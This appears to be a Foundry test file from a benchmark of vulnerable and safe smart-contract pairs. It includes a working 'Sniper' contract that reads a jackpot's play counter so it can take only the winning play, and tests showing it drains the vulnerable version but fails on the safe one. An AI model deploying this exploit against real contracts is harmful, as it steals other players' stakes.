// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Jackpot as V} from "../../src/pairs/B3_1/B31_03_vul.sol";
import {Jackpot as S} from "../../src/pairs/B3_1/B31_03_safe.sol";

// Plays only when its own play is the winning one, reading the counter in the same transaction.
// The prize can be claimed only in a later block, so playing and reverting when not winning
// is not possible: without the getter the attacker cannot learn the outcome before committing.
contract Sniper {
    function tryWin(address jackpot) external payable returns (bool) {
        (bool ok, bytes memory ret) = jackpot.staticcall(abi.encodeWithSignature("count()"));
        if (!ok || abi.decode(ret, (uint256)) % 10 != 9) return false;
        (bool played,) = jackpot.call{value: 0.1 ether}(abi.encodeWithSignature("play()"));
        return played;
    }
    function claim(address jackpot) external returns (bool ok) {
        (ok,) = jackpot.call(abi.encodeWithSignature("claim()"));
    }
    receive() external payable {}
}

contract B31_03Test is ACTest {
    function _players(address j, uint256 n) internal {
        for (uint256 i = 0; i < n; i++) {
            address p = address(uint160(0x3000 + i));
            vm.deal(p, 0.1 ether);
            vm.prank(p); (bool ok,) = j.call{value: 0.1 ether}(abi.encodeWithSignature("play()")); require(ok);
        }
    }

    function test_B31_03_exploit_vul() public {
        address j = address(new V());
        Sniper s = new Sniper(); vm.deal(attacker, 1 ether);
        _players(j, 9);
        vm.prank(attacker);
        assertTrue(s.tryWin{value: 0.1 ether}(j));      // reads count == 9 and takes the 10th play
        vm.roll(block.number + 1);
        assertTrue(s.claim(j));
        assertEq(address(s).balance, 1 ether);
    }

    function test_B31_03_exploit_safe() public {
        address j = address(new S());
        Sniper s = new Sniper(); vm.deal(attacker, 1 ether);
        _players(j, 9);
        vm.prank(attacker);
        assertFalse(s.tryWin{value: 0.1 ether}(j));     // no getter: the counter cannot be read on-chain
        assertEq(address(s).balance, 0.1 ether);         // its stake is returned unused
    }

    function _legit(address j) internal {
        _players(j, 9);
        vm.deal(bob, 0.1 ether);
        vm.prank(bob); (bool ok,) = j.call{value: 0.1 ether}(abi.encodeWithSignature("play()")); require(ok);
        vm.roll(block.number + 1);
        vm.prank(bob); (ok,) = j.call(abi.encodeWithSignature("claim()")); require(ok);
        assertEq(bob.balance, 1 ether);                  // the 10th player wins the pot
    }
    function test_B31_03_legit_vul() public { _legit(address(new V())); }
    function test_B31_03_legit_safe() public { _legit(address(new S())); }
}
